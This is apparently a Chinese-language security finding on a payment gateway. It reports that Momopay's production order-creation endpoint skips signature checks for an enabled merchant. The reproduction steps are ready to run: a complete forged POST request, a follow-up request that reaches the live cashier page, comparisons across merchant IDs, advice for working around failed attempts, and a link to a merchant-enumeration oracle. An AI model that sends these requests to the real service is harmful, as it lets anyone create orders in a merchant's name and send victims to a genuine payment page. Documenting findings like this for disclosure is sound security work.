# Momopay 生产 /npay/UtInRecordApi/orderGateWay 对已启用商户不校验 sign（签名失守建单）

## 原理
生产支付网关建单接口对**已启用且 API 开关打开**的商户完全不校验 sign 参数：sign=<REDACTED>（未按任何 MD5 规则构造）即被受理，成功创建收款订单并完整下发 pay_url（cashier.momopay.net/v2）与收银台 access token，cashier 页 200 可达。

关键判别：对 M10001/M10002 打此接口得到 403「商户API访问受限，禁止创建订单」，**这不是验签成功也不是 IP 白名单**——同一来源 IP 在 M20001 上直接放行，无需任何 CF-Connecting-IP/XFF 伪造。该 403 实为商户级业务开关/状态闸；M20001 开关打开而验签未实现/未启用。

后果：任何获知商户系统编号（sys_no）的第三方均可冒名建单，把受害用户引到真实收银台付款（代收资金链路可被任意驱动）。

## 前置条件
- 目标：https://api.momopay.net（CF 正常路径即可，无需绕）
- sys_no=M20001（已确认存在、已配 signKey、API 开启的商户；可用 /npay/AjaxOpen/preCheck 枚举确认）
- 无需登录、无需 Cookie、无需 Authorization、无需签名
- M20001/M20002 系商户的参数校验链比 M10001 多一个必填 order_ip（缺失报 Missing parameter order_ip）

## 复现步骤

1) 建单（sign 任意死值）：

```
POST /npay/UtInRecordApi/orderGateWay
Content-Type: application/x-www-form-urlencoded

sys_no=M20001&order_id=EXT-TEST-001&order_amount=1.00&user_id=U1&order_time=2026-11-13+12:00:00&pay_user_name=Zhang&order_ip=1.2.3.4&sign=<REDACTED>
```

判据（成功）：HTTP 200，返回 order_no（COL…）与 send_url（含 cashier access token），如：
`{"code":111,"data":{"order_no":"COL20261113074233355674","send_url":"https://cashier.momopay.net/v2/?orderNo=COL20261113074233355674&access=..."},"status":"success"}`

2) 验证 pay_url 真实可达：

```
GET https://cashier.momopay.net/v2/?orderNo=<order_no>&access=<token>
```

判据：200，返回收银台 SPA 页面（约 4.9KB），证明整条代收链路可被任意第三方驱动。

3) 对照实验（证明 403 是业务开关非 IP 闸/验签）：

同参数分别把 sys_no 换成 M10001 / M10002 / M20002 各发一次：
- M10001/M10002 → 403 `{"code":403,"message":"商户API访问受限，禁止创建订单"}`
- M20002 → 403 `{"code":403,"message":"商户已停用"}`
- M20001 → 200 建单成功（同一来源 IP，无任何头伪造）

## 失败常见原因
- `Missing parameter order_ip`：该商户链必填 order_ip，补上即可
- 403「商户API访问受限」：该商户 API 开关未开，不是签名问题，换其他已启用商户（先用 preCheck 枚举）
- 403「商户已停用」：商户状态停用
- preCheck 403「Merchant sign key not configured」/404「Merchant not found」：用于确认商户存在性与 signKey 配置状态

## 相关
- 同平台 /npay/AjaxOpen/preCheck 商户存在性枚举（404/403 分叉 oracle）：条目 momopay-prod-npay-precheck-merchant-enumeration-oracle